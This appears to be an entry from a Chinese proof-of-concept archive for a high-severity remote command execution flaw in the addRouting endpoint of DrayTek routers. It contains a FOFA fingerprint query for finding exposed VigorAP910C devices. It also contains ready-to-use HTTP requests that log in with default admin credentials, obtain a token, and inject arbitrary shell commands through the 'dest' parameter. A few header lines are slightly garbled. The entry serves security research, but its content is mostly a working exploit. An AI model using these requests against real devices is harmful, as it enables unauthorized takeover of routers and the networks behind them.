---
title: draytek路由器addrouting命令执行漏洞
cve: ''
severity: 高危
type: 远程命令执行
vendor: ''
product: draytek路由器
published: '2024-04-18'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2024-6822.html
biupoc_url: https://poc.biu.life/ti/k1xQQjwp-PMAvLVq-_zIo5Q-REEyNqMXcGlClZR4M_AWlrBxT0E-_epBjHKskmyCLvAHG5034LPmcF-bbCzeHH09cXphjW8
references:
- https://www.ddpoc.com/DVB-2024-6822.html
---

# draytek路由器addrouting命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/k1xQQjwp-PMAvLVq-_zIo5Q-REEyNqMXcGlClZR4M_AWlrBxT0E-_epBjHKskmyCLvAHG5034LPmcF-bbCzeHH09cXphjW8) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：远程命令执行
- **影响产品**：draytek路由器
- **收录日期**：2024-04-18
- **PoC 状态**：Public

## 描述

draytek路由器addrouting命令执行漏洞,攻击者可利用该漏洞执行任意命令，控制服务器。

## PoC

```http
## draytek路由器addrouting命令执行漏洞



## fofa

```

header="realm="VigorAP910C"

```





## poc

```

获取token

GET /opmode.asp HTTP/1.1

Host:

Authorization: Basic YWRtaW46YWRtaW4=

Referer:{{Hostname}}  

ser-Agent: Mozilla/5.0 - |



执行命令

GET /goform/addRouting?AuthStr={{token}}&dest=||+echo+$(+{{rce}})%3b%23a HTTP/1.1

Host:

Authorization: Basic YWRtaW46YWRtaW4=  R

eferer:{{Hostname}}

User-Agent: Mozilla/5.0

```
```

独立文件：[`pocs/2024/2024_draytek路由器addrouting命令执行漏洞.http`](../../pocs/2024/2024_draytek路由器addrouting命令执行漏洞.http)


## 参考链接

- https://www.ddpoc.com/DVB-2024-6822.html
